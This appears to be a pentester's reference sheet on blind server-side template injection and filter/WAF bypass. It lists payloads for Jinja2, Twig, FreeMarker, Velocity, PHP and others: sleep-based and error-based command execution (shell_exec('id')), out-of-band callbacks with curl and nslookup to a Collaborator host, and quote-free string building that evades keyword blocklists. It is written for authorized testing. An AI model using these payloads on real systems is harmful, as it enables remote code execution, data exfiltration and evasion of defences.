# Blind exploitation and filter / WAF bypass

Distilled from notes 06, 10, 14, 05, 01. Paraphrased.

## Blind SSTI (output not rendered)

When code runs but the result never appears on the page (Dust.JS eval'd `if` condition, Twig filter whose return is internal, async pipelines):

**1. Time-based** - add a measurable delay to prove execution (you must guess the OS-command syntax for the engine):
- Velocity `...getRuntime().exec("sleep 10").waitFor()`; Jinja2 `os.popen('sleep 10')`; ERB `` `sleep 10` ``.
- Weakness: needs the right language guessed; slow for data extraction.

**2. Error-based** (note 10, novel) - trigger an error whose message REFLECTS the injected code's output, so you read output even when the result isn't rendered. Works where injection only allows EXPRESSIONS:
- Python: `getattr("", OUTPUT)` reflects an arbitrary-length string (vs `int(str)` which truncates at 199 chars). Jinja2: `{{ cycler.__init__.__globals__.__builtins__.getattr("", OUTPUT) }}` or `{% include OUTPUT %}` (TemplateNotFound).
- PHP: `call_user_func(OUTPUT)` (fatal error, reflects on page); full command output via `shell_exec()` (not `system()`, which returns only the first line).
- `OUTPUT` = the expression whose value you want to read (e.g. `shell_exec('id')`).
- Reflecting errors come from nonexistent files/attrs/functions and null/undefined interactions; SYNTAX errors give nothing (they abort before your code runs). Add an invalid prefix like `Y:/A:/` so valid-looking output still errors.

**3. Boolean error-based blind** (note 10) - when verbose errors are DISABLED, detect WHETHER an error occurred and extract the target value one boolean at a time (like Error-Based Blind SQLi `CASE WHEN 1=1 THEN 1 ELSE json('') END`). Trigger the error in the FALSE branch so unrelated errors don't cause false positives; avoid statements/ternary (unsupported in many contexts). Automate by comparing responses to a numeric-payload baseline: HTTP code, time, length (bytes/chars), word/line/header/cookie/redirect counts, Content-Type, Server header; stable = within 5%; use two near-identical payload pairs to dodge WAF/random noise.

**4. Generic language-agnostic detection** (note 10): `(1/0).zxy.zxy` triggers an error in any language (division by zero + attribute access forces evaluation even where `1/0` returns NaN like JS). Read the language from the error text/keywords. Tooling: SSTImap (open source) implements error-based, boolean-error-based, time-based, and generic detection.

**5. Out-of-band (OAST)** - when there is no visible channel at all, prove execution with a callback (DNS/HTTP to Burp Collaborator): e.g. `curl http://COLLAB/`, `nslookup COLLAB`, or an engine's HTTP-fetch builtin. (This is an active-testing step - gated to an authorized engagement with a Collaborator-style server.)

## Filter / auto-escape / WAF bypass

Auto-escaping and quote filters do NOT stop native string-building (note 06). Rebuild blocked strings without quotes:

**String construction without quotes:**
- Python/Mako/Smarty/Blade: `chr(105)+chr(100)` = "id"; Jinja2 globals-string slice `{{self.__init__.__globals__.__str__()[1786:1788]}}`.
- Groovy: `((char)105).toString()`.
- FreeMarker: `?lower_abc` (1->a, 2->b, 27->aa), `?upper_abc`, `1.1?c[1]` for a dot (note 14 beat an "un-allowed content" keyword filter by rebuilding the whole Execute payload).
- Twig: `block`+`_charset`+`split`+`map`: `{%block U%}id000passthru{%endblock%}{%set x=block(_charset|first)|split(000)%}{{[x|first]|map(x|last)|join}}`.
- Razor: build "whoami" from an `int[]` with `(char)c`.

**Keyword blocklist (`__class__`, `_self`, `?new()`, `{{`):**
- Jinja2: `|attr('__class__')` instead of `.__class__`; `request|attr('application')`; `request.args`/`request.cookies` indirection to smuggle the blocked word as a parameter value; `{%...%}` statement tags when `{{...}}` is filtered; concatenation `"__cla"+"ss__"`.
- FreeMarker: `?lower_abc` char-building (above).
- Split dangerous tokens across lines / template statements when a word-blocklist scans single lines (Jade/Pug, note 01).

**No-space payloads:** Groovy `/**/` comments; template-specific whitespace-control tags.

**Double-rendering:** if output is rendered twice, `_context`/`_charset` Twig variants and nested `{{...}}` payloads fire on the second pass (note 06).

## Caution
Error-based and OAST techniques reach real infrastructure. Error-based reflects whatever your code returns (could include real data); OAST sends outbound requests. Keep PoCs benign and only run active variants inside an authorized, scoped engagement (see `../../../CLAUDE.md`).
